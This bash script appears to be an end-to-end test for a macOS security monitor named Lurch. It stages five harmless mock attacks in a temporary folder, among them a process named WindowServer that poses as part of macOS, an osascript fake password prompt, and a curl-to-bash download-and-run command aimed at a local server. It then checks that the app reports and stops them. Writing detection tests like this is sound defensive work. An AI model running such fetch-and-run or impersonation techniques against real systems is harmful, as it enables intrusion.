#!/bin/bash
# Acts out attacks, harmlessly, and checks that the built app notices each one. Takes under a minute.
# Everything happens in a temporary folder; nothing is installed and no window asks for anything.
cd "$(dirname "$0")/.."
T=$(mktemp -d); app="$PWD/dist/Lurch.app"; bin="$app/Contents/MacOS/Lurch"
trap 'pkill -f "$bin.*$T"; pkill -f "$T/"; kill $(jobs -p) 2>/dev/null' EXIT
mkdir -p "$T/startup" "$T/web"
cat > "$T/startup/old.plist" <<< '<plist version="1.0"><dict><key>Label</key><string>old</string><key>Program</key><string>/usr/bin/true</string></dict></plist>'
echo 'int sleep(int); int main() { for (;;) sleep(1); }' > "$T/x.c"
cc -w "$T/x.c" -o "$T/update-helper" && cp "$T/update-helper" "$T/WindowServer"
echo 'sleep 5' > "$T/web/x"
port=$((20000 + RANDOM % 20000))
python3 -m http.server $port --bind 127.0.0.1 --directory "$T/web" >/dev/null 2>&1 &
start() { open -n "$app" --args -notify NO -onHisOwn NO -every 5 -supportDir "$T/$1" -startupDir "$T/startup" "${@:2}"; }
fails=0
want() { if grep -q "\"security\".*$2\|$2.*\"security\"" "$T/$1/history.jsonl" 2>/dev/null; then echo "ok    $3"; else echo "FAIL  $3"; fails=1; fi; }

start see; sleep 5
"$T/update-helper" & helper=$!
"$T/WindowServer" & fake=$!
osascript -e 'delay 6 -- hidden answer' &
bash -c "curl -s http://127.0.0.1:$port/x | bash; true" &
cp "$T/startup/old.plist" "$T/startup/new.plist"
sleep 12
want see 'unknown program is running' "an unsigned program in a temporary folder"
want see 'not the real one' "a program posing as part of macOS"
want see 'asking for a password' "a fake password window"
want see 'without being saved' "a pasted download-and-run command"
want see 'starts by itself' "a new startup item"
n=$(grep -c security "$T/see/history.jsonl"); echo "      $n findings for 5 attacks"
echo "      looking once a second used $(ps -Axo time=,args= | grep "$T/see" | grep -v grep | awk 'NR==1{print $1}') of processor time in 17 s"
pkill -f "$bin.*$T/see"
start stop -autoAction "Stop It"; sleep 9
for p in $helper $fake; do kill -0 $p 2>/dev/null && { echo "FAIL  Stop It"; fails=1; }; done
want stop 'unknown program' "it is found again when Lurch starts later"
grep -q 'Stopped update-helper' "$T/stop/history.jsonl" && echo "ok    Stop It stops it" || { echo "FAIL  Stop It stops it"; fails=1; }
[ -n "$1" ] && cat "$T"/*/history.jsonl > "$1/guard.txt"
exit $fails
